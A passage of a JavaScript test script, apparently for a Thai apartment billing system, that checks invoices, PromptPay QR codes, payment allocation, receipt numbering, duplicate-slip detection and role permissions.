  const decodeM = (m) => { const n = m.length, sc = 4, q = 4, W = (n + 2 * q) * sc, px = new Uint8ClampedArray(W * W * 4).fill(255);
    for (let y = 0; y < n; y++) for (let x = 0; x < n; x++) if (m[y][x]) for (let dy = 0; dy < sc; dy++) for (let dx = 0; dx < sc; dx++) { const i = (((y + q) * sc + dy) * W + (x + q) * sc + dx) * 4; px[i] = px[i + 1] = px[i + 2] = 0; }
    const r = jsQR(px, W, W); return r && r.data; };
  check('บัญชีหลักพร้อมเพย์ → mode promptpay + เลขบัญชีเต็ม', [b311.pay.mode, b311.pay.bank, b311.pay.accountNo, b311.pay.accountName], ['promptpay', 'ธนาคารหลัก', '1112223334', 'ชื่อบัญชีหลัก']);
  check('QR ถอดได้ payload พร้อมเพย์ของยอดบิล (สตางค์ตรงเป๊ะ)', decodeM(b311.pay.qr.matrix), billPpPayload_('เบอร์โทร', '0812345678', b311.total));
  check('ข้อมูลบิลไม่ส่งหมายเลขพร้อมเพย์ออกไป', JSON.stringify(d1).indexOf('0812345678') < 0, true);

  // บัญชีรายห้อง
  bs('billRoom.save', { rooms: ['312'], patch: { accountId: accImg.id } });
  bs('billRoom.save', { rooms: ['316'], patch: { accountId: accNo.id } });
  const d2 = doc().data;
  check('บัญชีของห้องมาก่อนบัญชีหลัก: 312 รูป QR + ข้อความโอนตามยอด', (p => [p.mode, p.qrImage === qrFile.id, p.hint, p.qr, p.accountNo])(B('312', d2).pay), ['image', true, 'กรุณาโอนตามยอดในบิล', null, '2223334445']);
  check('316 บัญชีมีแต่เลขที่ → mode account', (p => [p.mode, p.accountNo, p.qr, p.qrImage])(B('316', d2).pay), ['account', '3334445556', null, '']);
  check('311 ยังใช้บัญชีหลัก', B('311', d2).pay.mode, 'promptpay');
  bs('billRoom.save', { rooms: ['316'], patch: { accountId: accHid.id } });
  const d3 = doc().data;
  check('บัญชีซ่อนจากผู้เช่า → ไม่แสดงบัญชี/QR + คำเตือนเจ้าของ', [B('316', d3).pay.mode, B('316', d3).pay.hidden, B('316', d3).pay.accountNo, B('316', d3).pay.qr, d3.warnings.some(w => /ห้อง 316.*ซ่อนจากผู้เช่า/.test(w))], ['none', true, undefined, undefined, true]);
  check('บัญชีซ่อน: ไม่หลุดเลขบัญชี/พร้อมเพย์ในข้อมูล', /4445556667|1234567890121/.test(JSON.stringify(d3)), false);
  bs('billRoom.save', { rooms: ['316'], patch: { accountId: '' } });
  check('ห้องไม่มี accountId → บัญชีหลัก', B('316', doc().data).pay.mode, 'promptpay');
  check('ระบุห้อง → ได้เฉพาะห้องนั้น', doc({ rooms: ['312'] }).data.bills.map(b => b.room), ['312']);
  check('rooms ไม่ใช่รายการ → ok:false', doc({ rooms: '312' }).ok, false);

  // ยอดไม่ถึง/พร้อมเพย์เสีย → ไม่พัง
  check('พร้อมเพย์ + รูป QR: ใช้พร้อมเพย์ก่อน', (() => { bs('billAccount.save', { record: { id: accMain.id, qrImage: qrFile.id } }); return B('311').pay.mode; })(), 'promptpay');

  // บิลออกแล้ว → ใช้สำเนา ไม่คำนวณสด
  const before = dd;
  const issued = B('311');
  check('บิลออกแล้ว: isDraft=false มีเลขที่/วันที่/ยอดเท่าตอนออก', [issued.isDraft, issued.status, /^INV203105\d{6}$/.test(issued.docNo), issued.total, issued.issueDate.length], [false, 'ออกแล้ว', true, B('311', before).total, 10]);
  check('บิลออกแล้ว: บรรทัดมีข้อมูลมิเตอร์ที่ถ่ายสำเนาไว้', issued.lines.filter(l => l.kind === 'elec')[0].meter, { prev: 5000, cur: 5100, units: 100, months: 1 });
  // เปลี่ยนค่าตั้งภายหลัง → บิลที่ออกแล้วต้องไม่เปลี่ยน
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 9999, elecRate: 20 } });
  const after = B('311');
  check('เปลี่ยนค่าเช่า/ราคาไฟภายหลัง → บิลที่ออกแล้วยังเป็นสำเนาเดิมทุกสตางค์', [after.lines, after.subtotal, after.roundAdjust, after.total, after.totalText, after.docNo], [issued.lines, issued.subtotal, issued.roundAdjust, issued.total, issued.totalText, issued.docNo]);
  check('ผลรวมบรรทัด + ปัดเศษ = ยอดรวม (ทุกบิล)', doc().data.bills.every(b => b.lines.reduce((a, l) => a + l.satang, 0) + b.roundAdjust === b.total || b.lines.reduce((a, l) => a + l.satang, 0) === b.total), true);
  // ป้ายส่งแล้ว
  const ms1 = (id, sent, as) => (as || bs)('billInv.markSent', { id, sent });
  check('markSent: นับเป็นคำสั่งเขียน + ต้องเป็นผู้แก้ไข', [WRITE_ACTIONS.test('billInv.markSent'), MUTATING_ACTIONS.test('billInv.markSent'), vs('billInv.markSent', { id: issued.invoiceId, sent: true }).ok], [true, true, false]);
  check('บิลที่ออกแล้วยังไม่มีป้ายส่งแล้ว', [B('311').sentAt, readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === issued.invoiceId)[0].sentAt || ''], ['', '']);
  const mk1 = ms1(issued.invoiceId, true);
  const row1 = () => readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === issued.invoiceId)[0];
  check('markSent true: บันทึกเวลา+ผู้ส่ง · billInv.doc/get เห็น sentAt', [mk1.ok, !!row1().sentAt, row1().sentBy !== undefined, B('311').sentAt === row1().sentAt, mk1.data.rooms.filter(r => r.room === '311')[0].invoice.sentAt === row1().sentAt], [true, true, true, true, true]);
  const t1 = row1().sentAt;
  check('markSent: ยอดและเลขที่ไม่เปลี่ยน', [row1().docNo, row1().total], [issued.docNo, issued.total]);
  check('markSent ซ้ำ = อัปเดตเวลา + ประวัติ "ส่งบิลซ้ำ"', (() => { ms1(issued.invoiceId, true); const h = JSON.parse(row1().history).map(x => x.action); return [row1().sentAt >= t1, h.slice(-2)]; })(), [true, ['ส่งบิล', 'ส่งบิลซ้ำ']]);
  check('markSent false: ล้างป้าย + ประวัติ', (() => { ms1(issued.invoiceId, false); return [row1().sentAt, row1().sentBy, JSON.parse(row1().history).pop().action, B('311').sentAt]; })(), ['', '', 'ยกเลิกป้ายส่งแล้ว', '']);
  check('markSent false ตอนยังไม่มีป้าย = ไม่ทำอะไร (ไม่เพิ่มประวัติ ไม่เปลี่ยน updatedAt)', (() => { const h0 = row1().history, u0 = row1().updatedAt; const r = ms1(issued.invoiceId, false); return [r.ok, row1().history === h0, row1().updatedAt === u0]; })(), [true, true, true]);
  check('markSent: ค่า sent ไม่ชัดเจน → ok:false', ms1(issued.invoiceId, 'maybe').ok, false);
  check('markSent: ไม่พบบิล → ok:false', ms1('nope', true).ok, false);
  ms1(issued.invoiceId, true);
  // บิลยกเลิกไม่ส่งมา · ห้องว่างไม่ส่งมา
  bs('billInv.cancel', { id: issued.invoiceId, reason: 'ทดสอบยกเลิก' });
  check('บิลยกเลิก → ไม่อยู่ในผล (กลับเป็นร่างคำนวณสด)', (b => [b.isDraft, b.docNo])(B('311')), [true, '']);
  check('markSent: บิลที่ยกเลิกแล้วใส่ป้ายไม่ได้', [ms1(issued.invoiceId, true).ok, /ยกเลิกแล้ว/.test(ms1(issued.invoiceId, true).error)], [false, true]);
  { bs('billInv.saveDraft', { month: MONTH, room: '311', extras: [], note: 'ร่างใหม่' }); const dr = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311' && r.month === MONTH && r.status === 'ร่าง')[0]; check('markSent: บิลร่างใส่ป้ายไม่ได้', dr ? ms1(dr.id, true).ok : 'no-draft', false); }
  setStatus('314', 'ว่าง');
  check('ห้องว่างไม่อยู่ในผล', B('314'), undefined);
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 3000, elecRate: 6.55 } });
}
onCloudflare_ = _cfHost;

console.log('\n── 1d-4. อัปเกรด: ตารางบิลรุ่นเก่า (ไม่มีคอลัมน์ sentAt/sentBy) ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const sh = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('BillInvoices');
  const n = SCHEMA['BillInvoices'].length;
  const oldHdr = SCHEMA['BillInvoices'].slice(0, n - 2).map(c => c.label);
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-old', month: '2031-06', room: '311', tenant: 'ผู้เช่าเก่า', status: 'ออกแล้ว', docNo: 'INV203106000001', issueDate: '2031-05-31', dueDate: '2031-06-10', lines: '[]', extras: '[]', note: 'x', subtotal: 100, roundAdjust: 0, total: 100, issuedBy: 'a', issuedAt: '2031-05-31T00:00:00.000Z', history: '[]', updatedAt: '2031-05-31T00:00:00.000Z' });
  // ทำให้ชีตเหมือนรุ่นก่อน 1d: หัวตารางเหลือ 22 ช่อง ไม่มีสองคอลัมน์สุดท้าย
  sh.getRange(1, n - 1, sh.getMaxRows(), 2).clearContent();
  check('จำลองรุ่นเก่า: หัวตารางไม่มี sentAt/sentBy', sh.getRange(1, 1, 1, sh.getLastColumn()).getValues()[0].indexOf(SCHEMA['BillInvoices'][n - 2].label), -1);
  const rows = readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === 'BI-old');
  check('อ่านบิลเก่าได้หลังเพิ่มคอลัมน์ ข้อมูลเดิมไม่เปลี่ยน', [rows.length, rows[0].docNo, rows[0].total, rows[0].tenant, rows[0].sentAt || ''], [1, 'INV203106000001', 100, 'ผู้เช่าเก่า', '']);
  check('หัวตารางครบรุ่นใหม่', sh.getRange(1, 1, 1, SCHEMA['BillInvoices'].length).getValues()[0].map(String), SCHEMA['BillInvoices'].map(c => c.label));
  const r2 = bs('billInv.markSent', { id: 'BI-old', sent: true });
  check('ส่งบิลเก่าได้หลังอัปเกรด', [r2.ok, !!readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === 'BI-old')[0].sentAt], [true, true]);
  check('billInv.get เดือนนั้นยังทำงาน (บิลเก่ามี sentAt ใหม่)', bs('billInv.get', { month: '2031-06' }).data.rooms.filter(r => r.room === '311')[0].invoice.sentAt !== '', true);
}
onCloudflare_ = _cfHost;

console.log('\n── 1e-1. รับเงิน + ใบเสร็จ RC: ตัดบิล · เครดิต · เลขเอกสาร · สลิปซ้ำ · ยกเลิก · ล็อกบิล ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const edSes = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const ed = (action, p) => api(action, Object.assign({ _session: edSes }, p || {}));
  const pays = (f) => readRows_(SHEETS.BILL_PAYMENTS).filter(f || (() => true));
  const invRow = (id) => readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === id)[0];
  const mkInv = (id, room, month, total, extra) => insertRow_(SHEETS.BILL_INVOICES, Object.assign({
    id, month, room, tenant: 'ผู้เช่า ' + room, status: 'ออกแล้ว', docNo: 'INV' + month.replace('-', '') + String(Number(id.slice(-4))).padStart(6, '0'),
    issueDate: month + '-01', dueDate: month + '-10', lines: '[]', extras: '[]', note: '', subtotal: total, roundAdjust: 0, total,
    issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' }, extra || {}));
  const rec = (p, as) => (as || bs)('billPay.record', Object.assign({ room: '311', payDate: '2026-03-05', amount: 100, channel: 'เงินสด', confirm: true }, p));
  const outRoom = (room) => bs('billPay.outstanding', {}).data.rooms.filter(r => r.room === room)[0];
  const finRows = () => readRows_(SHEETS.FINANCE);
  readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.status === 'ออกแล้ว') updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });   // ล้างบิลของชุดทดสอบก่อนหน้า ไม่ให้ปนกับบิลค้างของชุดนี้
  bs('billBuilding.save', { values: { bill_rc_horga_last: '' } });
  insertRow_(SHEETS.BILL_ACCOUNTS, { id: 'ACC-e1', bank: 'ธนาคารทดสอบ', accountName: 'บัญชีทดสอบ', promptpayType: 'ไม่มี' });

  // ---- สิทธิ์ / เส้นทาง ----
  check('record/confirm/reject นับเป็นคำสั่งเขียน+ต้องเป็นผู้แก้ไข · cancel ต้องเป็นผู้ดูแล · list/outstanding อ่านอย่างเดียว',
    [['record', 'confirm', 'reject', 'cancel'].map(a => WRITE_ACTIONS.test('billPay.' + a) && MUTATING_ACTIONS.test('billPay.' + a)),
     ADMIN_ONLY_ACTIONS.test('billPay.cancel'), ADMIN_ONLY_ACTIONS.test('billPay.record'),
     WRITE_ACTIONS.test('billPay.list'), MUTATING_ACTIONS.test('billPay.outstanding')],
    [[true, true, true, true], true, false, false, false]);
  check('ไม่มีคำสั่งลบการรับเงิน', Object.keys(API_ROUTES).filter(k => /^billPay\./.test(k)).sort(), ['billPay.cancel', 'billPay.confirm', 'billPay.doc', 'billPay.edit', 'billPay.list', 'billPay.match', 'billPay.outstanding', 'billPay.record', 'billPay.reject']);
  check('ผู้ดูรับเงินไม่ได้ · ผู้แก้ไขรับได้แต่ยกเลิกไม่ได้', [rec({}, vs).ok, rec({ amount: 1, payDate: '2026-02-01' }, ed).ok], [false, true]);
  const edPay = pays()[0];
  check('ผู้แก้ไขยกเลิกใบเสร็จไม่ได้', ed('billPay.cancel', { id: edPay.id, reason: 'ทดสอบ' }).ok, false);
  check('ผู้ดูดูรายการได้แต่ไม่เห็นรูปสลิป', (r => [r.ok, r.data.payments.every(p => !('slips' in p) || p.slips.length === 0)])(vs('billPay.list', {})), [true, true]);
  bs('billPay.cancel', { id: edPay.id, reason: 'ล้างรายการทดสอบสิทธิ์' });

  // ---- ตรวจข้อมูลเข้า ----
  const before = pays().length, finBefore = finRows().length;
  const bad = (p) => rec(p).ok;
  check('ห้องไม่มี/ว่าง → ปฏิเสธ', [bad({ room: '999' }), bad({ room: '' })], [false, false]);
  check('ยอดต้องเป็นสตางค์จำนวนเต็ม > 0 และไม่เกินเพดาน', [0, -5, 10.5, 'abc', '', null, 10000000 * 100 + 1].map(a => bad({ amount: a })), [false, false, false, false, false, false, false]);
  check('วันที่ผิด/ในอนาคต/ว่าง → ปฏิเสธ', ['2099-01-01', '2026-02-30', 'xx', ''].map(d => bad({ payDate: d })), [false, false, false, false]);
  check('ช่องทางไม่ถูกต้อง · โอนต้องมีบัญชีที่มีจริง', [bad({ channel: 'บัตร' }), bad({ channel: 'โอน' }), bad({ channel: 'โอน', accountId: 'ไม่มี' })], [false, false, false]);
  check('slipRef สั้น/มีอักขระแปลก → ปฏิเสธ', [bad({ channel: 'โอน', accountId: 'ACC-e1', slipRef: 'ABC123' }), bad({ channel: 'โอน', accountId: 'ACC-e1', slipRef: 'ABCD 1234 !!' })], [false, false]);
  check('replacesDocNo ที่ไม่ใช่ใบยกเลิกของห้องนี้ → ปฏิเสธ', bad({ replacesDocNo: 'RC202603999999' }), false);
  check('ปฏิเสธทุกข้อข้างต้นแล้วไม่เขียนแถว/ไม่ลงรายรับ', [pays().length, finRows().length], [before, finBefore]);

  // ---- ตัดบิลเก่าสุดก่อน · แบ่งจ่าย · เครดิต ----
  mkInv('BI-e0003', '311', '2026-03', 150000);
  mkInv('BI-e0001', '311', '2026-01', 100000);
  mkInv('BI-e0002', '311', '2026-02', 200000);
  mkInv('BI-e0009', '311', '2026-02', 99999, { status: 'ยกเลิก' });       // ยกเลิกแล้วไม่ถูกตัด
  mkInv('BI-e0008', '311', '2026-04', 50000, { status: 'ร่าง', docNo: '' });  // ร่างไม่ถูกตัด
  const p1 = rec({ amount: 120000 });
  check('จ่ายครั้งแรก 1,200: ตัดม.ค. เต็ม แล้วต่อก.พ. 200 · ไม่มีเครดิต', [p1.ok, p1.data.payment.docNo, p1.data.payment.allocations.map(a => [a.docNo, a.month, a.satang]), p1.data.payment.creditAdded], [true, 'RC202603000001', [['INV202601000001', '2026-01', 100000], ['INV202602000002', '2026-02', 20000]], 0]);
  check('สถานะแถว: ยืนยันแล้ว ผู้ยืนยัน/เวลา · ผู้รับ ณ วันรับ = ชื่อผู้เช่า', (r => [r.status, r.payer, !!r.confirmedAt, r.channel, r.accountId])(pays(x => x.docNo === 'RC202603000001')[0]), ['ยืนยันแล้ว', 'ผู้เช่า 311', true, 'เงินสด', '']);
  const o1 = outRoom('311');
  check('ค้างชำระหลังจ่าย: ก.พ. เหลือ 1,800 · มี.ค. 1,500 (ร่าง/ยกเลิกไม่นับ)', o1.invoices.map(i => [i.month, i.paid, i.remaining]), [['2026-02', 20000, 180000], ['2026-03', 0, 150000]]);
  const f1 = finRows().filter(f => String(f.note).indexOf('RC202603000001') >= 0)[0];
  check('ลงรายรับ: รายรับ/รายรับค่าเช่า/บาท/วันที่/เดือนบิลแรก/ช่องทางเงินสด', [f1.flow, f1.kind, f1.amount, toIsoDate_(f1.date), f1.year, f1.month, f1.billMonth, f1.channel, /ห้อง 311/.test(f1.note)], ['รายรับ', 'รายรับค่าเช่า', 1200, '2026-03-05', 2026, 3, '2026-01', 'เงินสด', true]);
  check('แถวชำระผูก financeId', pays(x => x.docNo === 'RC202603000001')[0].financeId, f1.id);
  const p2 = rec({ amount: 180000, payDate: '2026-03-06' }), p3 = rec({ amount: 70000, payDate: '2026-03-07' });
  check('แบ่งจ่าย 3 ครั้ง ได้ 3 ใบเสร็จเลขเรียง 1-2-3 ไม่ซ้ำ', [p1, p2, p3].map(p => p.data.payment.docNo), ['RC202603000001', 'RC202603000002', 'RC202603000003']);
  check('ครั้งที่ 3 ตัด มี.ค. บางส่วน 700 → เหลือ 800', outRoom('311').invoices.map(i => [i.month, i.remaining]), [['2026-03', 80000]]);
  const p4 = rec({ amount: 200000, payDate: '2026-03-08' });
  check('จ่ายเกิน: ตัดมี.ค. 800 ที่เหลือ 1,200 เป็นเครดิต', [p4.data.payment.allocations.map(a => a.satang), p4.data.payment.creditAdded, outRoom('311').credit, outRoom('311').invoices.length], [[80000], 120000, 120000, 0]);
  check('ผลรวม allocations + creditAdded == amount ทุกใบ (เป็นสตางค์จำนวนเต็ม)', pays(x => x.status === 'ยืนยันแล้ว').every(r => JSON.parse(r.allocations).reduce((s, a) => s + a.satang, 0) + r.creditAdded === r.amount && Number.isInteger(r.amount)), true);
  const p5 = rec({ room: '312', amount: 30000 });
  check('ห้องไม่มีบิลค้าง: เครดิตทั้งก้อน ยังออกใบเสร็จ · ลงรายรับไม่มีเดือนบิล', [p5.ok, p5.data.payment.allocations.length, p5.data.payment.creditAdded, outRoom('312').credit, (f => f.billMonth)(finRows().filter(f => String(f.note).indexOf(p5.data.payment.docNo) >= 0)[0])], [true, 0, 30000, 30000, '']);
  check('ยอดบิลที่ชำระครบ → ชำระแล้ว (คำนวณสด)', (r => r && r.invoices.length)(outRoom('311')), 0);

  // ---- เลข RC ----
  const p6 = rec({ amount: 1000, payDate: '2026-04-02' });
  check('ข้ามเดือน (วันที่รับเงิน) เริ่ม 000001 ใหม่', p6.data.payment.docNo, 'RC202604000001');
  check('ค่าตั้ง bill_rc_horga_last: รูปแบบผิดถูกปฏิเสธ · ว่างรับได้', ['RC20260500004', 'rc202605000041', 'RC202613000001', 'RC2026050000411', 'INV202605000041'].map(v => bs('billBuilding.save', { values: { bill_rc_horga_last: v } }).ok).concat([bs('billBuilding.save', { values: { bill_rc_horga_last: '' } }).ok]), [false, false, false, false, false, true]);
  bs('billBuilding.save', { values: { bill_rc_horga_last: 'RC202605000041' } });
  check('เดือนเดียวกับค่า Horga → ต่อจาก 42 · เดือนอื่นไม่ใช้', [rec({ amount: 1000, payDate: '2026-05-10' }).data.payment.docNo, rec({ amount: 1000, payDate: '2026-04-20' }).data.payment.docNo], ['RC202605000042', 'RC202604000002']);
  bs('billBuilding.save', { values: { bill_rc_horga_last: 'RC202605000001' } });
  check('ค่า Horga ต่ำกว่าที่ออกแล้ว → ใช้เลขที่ออกแล้วเป็นหลัก', rec({ amount: 1000, payDate: '2026-05-11' }).data.payment.docNo, 'RC202605000043');
  bs('billBuilding.save', { values: { bill_rc_horga_last: '' } });
  // ยกเลิกแล้วเลขไม่ถูกใช้ซ้ำ + high-water
  const cxId = pays(x => x.docNo === 'RC202605000043')[0].id;
  const cx1 = bs('billPay.cancel', { id: cxId, reason: 'กรอกยอดผิด' });
  check('ยกเลิกแล้ว เลขถัดไปไม่ย้อนกลับมาใช้เลขเดิม', [cx1.ok, rec({ amount: 1000, payDate: '2026-05-12' }).data.payment.docNo], [true, 'RC202605000044']);
  PropertiesService.getScriptProperties().setProperty('BILL_RC_HW_202606', '9');
  check('high-water ใน script property กันเลขย้อนแม้ไม่มีแถว', [rec({ amount: 1000, payDate: '2026-06-01' }).data.payment.docNo, PropertiesService.getScriptProperties().getProperty('BILL_RC_HW_202606')], ['RC202606000010', '10']);
  insertRow_(SHEETS.BILL_PAYMENTS, { id: 'BP-full', status: 'ยกเลิก', docNo: 'RC202607999999', room: '311', amount: 100, history: '[]', allocations: '[]' });
  check('เลขเต็ม 999999 → error ชัดเจน ไม่เขียนแถวค้าง', (r => [r.ok, /เต็มแล้ว/.test(r.error), pays(x => x.payDate && toIsoDate_(x.payDate) === '2026-07-01').length])(rec({ amount: 1000, payDate: '2026-07-01' })), [false, true, 0]);

  // ---- สลิปซ้ำ ----
  const tr = (p) => rec(Object.assign({ room: '315', channel: 'โอน', accountId: 'ACC-e1', amount: 1000, confirm: false }, p));
  const s1 = tr({ slipRef: '015292143251ATF07188' });
  check('โอน + slipRef: บันทึก "รอตรวจ" ได้', [s1.ok, s1.data.payment.status, s1.data.payment.docNo], [true, 'รอตรวจ', '']);
  const s2 = tr({ slipRef: '015292143251atf07188'.toUpperCase(), room: '312' });
  check('สลิปซ้ำกับรายการรอตรวจ → ปฏิเสธ บอกว่าซ้ำกับรายการไหน', [s2.ok, /ซ้ำ/.test(s2.error), s2.error.indexOf(s1.data.payment.id) >= 0 || /รอตรวจ/.test(s2.error)], [false, true, true]);
  insertRow_(SHEETS.FINANCE, { id: 'FIN-slip', date: '2026-03-01', year: 2026, month: 3, flow: 'รายรับ', kind: 'รายรับอื่น ๆ', amount: 10, note: 'ref ZZTOP99887766' });
  check('สลิปซ้ำกับรายรับ-รายจ่ายเดิม (slipSeen_) → ปฏิเสธ', (r => [r.ok, /ซ้ำ/.test(r.error)])(tr({ slipRef: 'ZZTOP99887766' })), [false, true]);
  check('รอตรวจ: ไม่ตัดบิล ไม่ออกเลข ไม่ลงรายรับ', [JSON.parse(pays(x => x.id === s1.data.payment.id)[0].allocations || '[]').length, finRows().filter(f => String(f.note).indexOf('015292143251ATF07188') >= 0).length, outRoom('315').pending], [0, 0, 1]);
  mkInv('BI-e0101', '315', '2026-05', 1000);
  const c1 = bs('billPay.confirm', { id: s1.data.payment.id });
  const s1row = pays(x => x.id === s1.data.payment.id)[0];
  check('ยืนยันรายการรอตรวจ: ออกเลข+ตัดบิล+ลงรายรับในคำสั่งเดียว · note มี ref ให้เช็คซ้ำต่อ', [c1.ok, /^RC2026030000\d\d$/.test(s1row.docNo), s1row.status, invRow('BI-e0101') && outRoom('315') && outRoom('315').invoices.length, finRows().filter(f => String(f.note).indexOf('ref 015292143251ATF07188') >= 0).length], [true, true, 'ยืนยันแล้ว', 0, 1]);
  check('ยืนยันซ้ำ/ยืนยันแถวที่ไม่ใช่รอตรวจ → ปฏิเสธ', [bs('billPay.confirm', { id: s1.data.payment.id }).ok, bs('billPay.confirm', { id: 'ไม่มี' }).ok], [false, false]);
  const s3 = tr({ slipRef: 'REJ1234567890AB', room: '312' });
  check('ปฏิเสธรอตรวจ: ต้องมีเหตุผล · ไม่มีเลข · ไม่ลงรายรับ', [bs('billPay.reject', { id: s3.data.payment.id, reason: '' }).ok, bs('billPay.reject', { id: s3.data.payment.id, reason: 'ยอดไม่เข้า' }).ok, pays(x => x.id === s3.data.payment.id)[0].status, pays(x => x.id === s3.data.payment.id)[0].docNo], [false, true, 'ปฏิเสธ', '']);
  check('ปฏิเสธแล้ว ใช้สลิปเลขเดิมบันทึกใหม่ได้', tr({ slipRef: 'REJ1234567890AB', room: '312' }).ok, true);
  check('ปฏิเสธแถวที่ยืนยันแล้วไม่ได้ (ต้องยกเลิก)', bs('billPay.reject', { id: s1.data.payment.id, reason: 'ลองดู' }).ok, false);

  // ---- แก้รายการรอตรวจ (billPay.edit) ----
  const ePend = tr({ room: '315', slipRef: 'EDIT1234567890', amount: 1000 });
  const ePid = ePend.data.payment.id;
  const E = (p, as) => (as || bs)('billPay.edit', Object.assign({ id: ePid }, p));
  check('edit: นับเป็นคำสั่งเขียน + ต้องเป็นผู้แก้ไข (ผู้ดูแก้ไม่ได้)', [WRITE_ACTIONS.test('billPay.edit'), MUTATING_ACTIONS.test('billPay.edit'), ADMIN_ONLY_ACTIONS.test('billPay.edit'), E({ amount: 2000 }, vs).ok], [true, true, false, false]);
  const ed1 = E({ room: '312', amount: 2000, note: 'แก้ห้องและยอด', payDate: '2026-03-04' });
  const edRow = pays(x => x.id === ePid)[0];
  check('edit: แก้ห้อง/ยอด/วันที่/หมายเหตุ · ผู้จ่ายเปลี่ยนตามห้อง · ยังรอตรวจ ไม่มีเลข ไม่ตัดบิล', [ed1.ok, edRow.room, edRow.amount, edRow.payDate, edRow.note, edRow.payer, edRow.status, edRow.docNo, JSON.parse(edRow.allocations || '[]').length], [true, '312', 2000, '2026-03-04', 'แก้ห้องและยอด', 'ผู้เช่า 312', 'รอตรวจ', '', 0]);
  check('edit: ประวัติจดการแก้ · เลขอ้างอิงสลิปเดิมคงอยู่ (แก้ตัวเองไม่ถือว่าซ้ำ)', [JSON.parse(edRow.history).map(h => h.action), edRow.slipRef], [['บันทึกรอตรวจ', 'แก้รายการรอตรวจ'], 'EDIT1234567890']);
  const edBefore = JSON.stringify(pays(x => x.id === ePid)[0]);
  check('edit: ข้อมูลผิด → ปฏิเสธและไม่เปลี่ยนอะไร (ห้อง/ยอด/วันที่/ช่องทาง/บัญชี/ไม่มีอะไรให้แก้)', [E({ room: '999' }).ok, E({ amount: 0 }).ok, E({ amount: 10.5 }).ok, E({ payDate: '2099-01-01' }).ok, E({ channel: 'บัตร' }).ok, E({ accountId: 'ไม่มี' }).ok, E({}).ok, JSON.stringify(pays(x => x.id === ePid)[0]) === edBefore], [false, false, false, false, false, false, false, true]);
  const eCash = E({ channel: 'เงินสด' });
  check('edit: เปลี่ยนเป็นเงินสด → ล้างบัญชี · กลับเป็นโอนต้องมีบัญชี', [eCash.ok, pays(x => x.id === ePid)[0].accountId, E({ channel: 'โอน' }).ok, E({ channel: 'โอน', accountId: 'ACC-e1' }).ok, pays(x => x.id === ePid)[0].accountId], [true, '', false, true, 'ACC-e1']);
  check('edit: แถวที่ยืนยันแล้ว/ปฏิเสธแล้ว/ไม่พบ แก้ไม่ได้', [bs('billPay.edit', { id: p1.data.payment.id, amount: 5 }).ok, bs('billPay.edit', { id: s3.data.payment.id, amount: 5 }).ok, bs('billPay.edit', { id: 'ไม่มี', amount: 5 }).ok], [false, false, false]);
  bs('billPay.reject', { id: ePid, reason: 'ล้างรายการทดสอบแก้ไข' });

  // ---- ล็อกบิลที่มีใบเสร็จ ----
  const lockPay = rec({ room: '312', amount: 5000 });   // เครดิตล้วน — ไม่ล็อกบิล
  mkInv('BI-e0201', '312', '2026-02', 80000);
  const lp = rec({ room: '312', amount: 80000, payDate: '2026-03-10' });
  const lockErr = bs('billInv.cancel', { id: 'BI-e0201', reason: 'ออกผิด' });
  check('ยกเลิกบิลที่มีใบเสร็จยืนยันแล้ว → ปฏิเสธ บอกให้ยกเลิกใบเสร็จก่อน', [lp.ok, lockErr.ok, new RegExp('ยกเลิกใบเสร็จ ' + lp.data.payment.docNo + ' ก่อน').test(lockErr.error), invRow('BI-e0201').status], [true, false, true, 'ออกแล้ว']);
  mkInv('BI-e0202', '312', '2026-03', 60000);
  const pend = tr({ room: '312', slipRef: 'PEND1234567890', amount: 60000 });
  check('แถวรอตรวจไม่ล็อกบิล', [pend.ok, bs('billInv.cancel', { id: 'BI-e0202', reason: 'ออกผิดห้อง' }).ok], [true, true]);
  // ---- ยกเลิกใบเสร็จ ----
  const finBeforeCx = finRows().length;
  check('ยกเลิกใบเสร็จต้องมีเหตุผล · ไม่พบ → error', [bs('billPay.cancel', { id: lp.data.payment.id, reason: '' }).ok, bs('billPay.cancel', { id: 'ไม่มี', reason: 'ทดสอบ' }).ok, bs('billPay.cancel', { id: pend.data.payment.id, reason: 'ทดสอบ' }).ok], [false, false, false]);
  const cx2 = bs('billPay.cancel', { id: lp.data.payment.id, reason: 'รับเงินผิดห้อง' });
  const lpRow = pays(x => x.id === lp.data.payment.id)[0];
  check('ยกเลิกสำเร็จ: เลขคงอยู่ · สถานะยกเลิก · บิลกลับเป็นค้าง · แถว Finance หาย', [cx2.ok, lpRow.status, lpRow.docNo, lpRow.cancelReason, !!lpRow.cancelledAt, outRoom('312').invoices.map(i => i.remaining), finRows().length, finRows().some(f => f.id === lpRow.financeId)], [true, 'ยกเลิก', lp.data.payment.docNo, 'รับเงินผิดห้อง', true, [80000], finBeforeCx - 1, false]);
  check('ประวัติจดทุกการเปลี่ยนสถานะ (บันทึก → ยกเลิก)', JSON.parse(lpRow.history).map(h => h.action), ['รับเงิน', 'ยกเลิกใบเสร็จ']);
  check('ยกเลิกซ้ำไม่ได้ · หลังยกเลิกบิลยกเลิกได้', [bs('billPay.cancel', { id: lp.data.payment.id, reason: 'อีกที' }).ok, bs('billInv.cancel', { id: 'BI-e0201', reason: 'ออกผิดห้อง' }).ok], [false, true]);
  // ออกใหม่แทน
  const rep = rec({ room: '315', amount: 100, replacesDocNo: lpRow.docNo });
  check('replacesDocNo ของห้องอื่น → ปฏิเสธ', rep.ok, false);
  const rep2 = rec({ room: '312', amount: 100, replacesDocNo: lpRow.docNo });
